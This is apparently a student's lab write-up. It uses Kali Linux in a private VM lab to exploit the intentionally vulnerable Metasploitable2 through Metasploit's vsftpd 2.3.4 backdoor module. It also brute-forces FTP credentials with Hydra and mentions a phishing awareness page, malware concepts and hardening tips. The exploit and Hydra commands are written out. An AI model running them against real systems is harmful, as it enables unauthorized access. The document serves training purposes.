# APEXPLANET-Task-4-Ethical-Hacking-and-Security-Tools

# Ethical Hacking and Security Tools using Kali Linux

---

# Objective

To understand and demonstrate the basics of ethical hacking using Kali Linux tools. This task includes reconnaissance using Metasploit, password auditing with Hydra, password cracking using John the Ripper, phishing page simulation, malware analysis concepts, and system hardening techniques.

---

# Tools Used

- VMware Workstation Pro
- Kali Linux
- Metasploit Framework
- Hydra
- John the Ripper
- Nano Editor
- Firefox Browser

---

## Step 1: Launch VMware Workstation

VMware Workstation Pro was launched successfully.

### Screenshot

<img width="1915" height="1021" alt="Screenshot 2026-06-19 211244" src="https://github.com/user-attachments/assets/403c3cfb-6b94-4236-acd4-c01e45b8ca2a" />

---

## Step 2: Start Kali Linux

Kali Linux virtual machine was powered on.

<img width="1912" height="1021" alt="Screenshot 2026-06-19 211432" src="https://github.com/user-attachments/assets/82655a6a-4009-49db-8071-f4cea4037905" />


---

## Step 3: Open Terminal

Terminal was opened for network analysis and scanning.

<img width="1918" height="1018" alt="Screenshot 2026-06-19 211554" src="https://github.com/user-attachments/assets/6a1b9695-1ae2-4ddd-8926-ad576051d3d2" />

---

## Step 4: Start Metasploitable2

Metasploitable2 virtual machine was started.

Default Credentials:

Username: msfadmin

Password: msfadmin

<img width="1913" height="1027" alt="Screenshot 2026-06-19 211736" src="https://github.com/user-attachments/assets/edfabf2e-66cd-4d6b-83e8-87aeb6970968" />

---

# Step 5: Start Metasploit Framework

### Command

```bash
msfconsole
```

The Metasploit Framework was launched successfully.

### Screenshot

<img width="735" height="611" alt="Screenshot 2026-07-22 204337" src="https://github.com/user-attachments/assets/602d696c-1f36-49e1-a8ba-e4399516d4fa" />

---

# Step 6: Search for VSFTPD Exploit

### Command

```bash
search vsftpd 2.3.4
```

### Observation

The Metasploit Framework identified the **vsftpd 2.3.4 Backdoor Command Execution** exploit module.

### Screenshot

<img width="1090" height="317" alt="step 4" src="https://github.com/user-attachments/assets/40a42762-05a3-4dfd-9c16-988144b267d3" />

---

# Step 7: Load Exploit Module

### Command

```bash
use exploit/unix/ftp/vsftpd_234_backdoor
```

### Configure Target

```bash
set RHOST 192.168.152.128
set LHOST 192.168.152.129
show options
```

### Observation

Configured the exploit module with target and local host information.

### Screenshot

<img width="1918" height="480" alt="step 7 b" src="https://github.com/user-attachments/assets/f9f661ad-79c0-4b5f-9f7c-d6771f6df3db" />

---

# Step 8: Execute Exploit

### Command

```bash
run
```

### Observation

The exploit attempted to connect to the vulnerable FTP service.

The target reported that the backdoor service was already in use.

### Screenshot

<img width="965" height="123" alt="step 8" src="https://github.com/user-attachments/assets/fa9021e3-33df-41c9-9c4d-3d186d40d583" />

---

# Step 9: Execute Basic Commands

### Commands

```bash
whoami
pwd
```

### Observation

Verified the current user and working directory.

### Screenshot

<img width="515" height="146" alt="step 9" src="https://github.com/user-attachments/assets/26c491fa-7feb-41f6-8c7e-2631a3fd5e34" />

---

# Step 10: Password Auditing using Hydra

### Create Password File

```bash
echo "msfadmin" > pass.txt
```

### Run Hydra

```bash
hydra -l msfadmin -P pass.txt ftp://192.168.152.128
```

### Observation

Hydra successfully identified the valid FTP credentials.

Username:

```
msfadmin
```

Password:

```
msfadmin
```

### Screenshot

<img width="1818" height="368" alt="step 10" src="https://github.com/user-attachments/assets/e85307d3-d46b-4500-89db-55ea07076181" />

---

# Step 11: John the Ripper

### Command

```bash
john --help
```

### Observation

Verified that John the Ripper is installed and available for password cracking.

### Screenshot

<img width="1478" height="683" alt="step 11" src="https://github.com/user-attachments/assets/06b8bfa8-295c-4a80-bb54-f993cf454526" />

---

# Step 12: Phishing Simulation

Created a simple HTML login page for cybersecurity awareness and training purposes.

### Screenshot

<img width="1162" height="623" alt="step 12" src="https://github.com/user-attachments/assets/11b9c3d1-6f1d-496e-899c-168925511425" />

---

# Step 10: Malware Basics

Documented the basic malware analysis concepts.

Covered Topics

- Static Analysis
- Dynamic Analysis
- Sandbox
- Malware Types
    - Virus
    - Worm
    - Trojan
    - Ransomware
    - Spyware

### Screenshot

<img width="686" height="467" alt="step 13" src="https://github.com/user-attachments/assets/f90bcca6-b215-4a3c-927e-334a1c8ccc39" />

---

# Step 11: System Hardening

Implemented and documented common system hardening practices.

Recommendations

- Apply Security Updates
- Enable Firewall
- Disable Unused Services
- Strong Password Policy

### Screenshot

<img width="691" height="455" alt="step 14" src="https://github.com/user-attachments/assets/2085092d-0dcf-4732-87ff-db130f8fa166" />

---

# Results

- Successfully launched Kali Linux.
- Started Metasploit Framework.
- Identified the VSFTPD exploit module.
- Configured exploit parameters.
- Executed exploit against the target.
- Verified user information using shell commands.
- Performed password auditing using Hydra.
- Verified John the Ripper installation.
- Created a phishing awareness login page.
- Documented malware analysis concepts.
- Documented system hardening techniques.

---

# Conclusion

This task provided practical exposure to ethical hacking tools available in Kali Linux. Metasploit was used for reconnaissance and exploitation, Hydra for password auditing, John the Ripper for password cracking awareness, and a phishing simulation page was created for educational purposes. Malware analysis concepts and system hardening recommendations were also studied to understand defensive cybersecurity practices.

---

# About

**Ethical Hacking and Security Tools using Kali Linux**
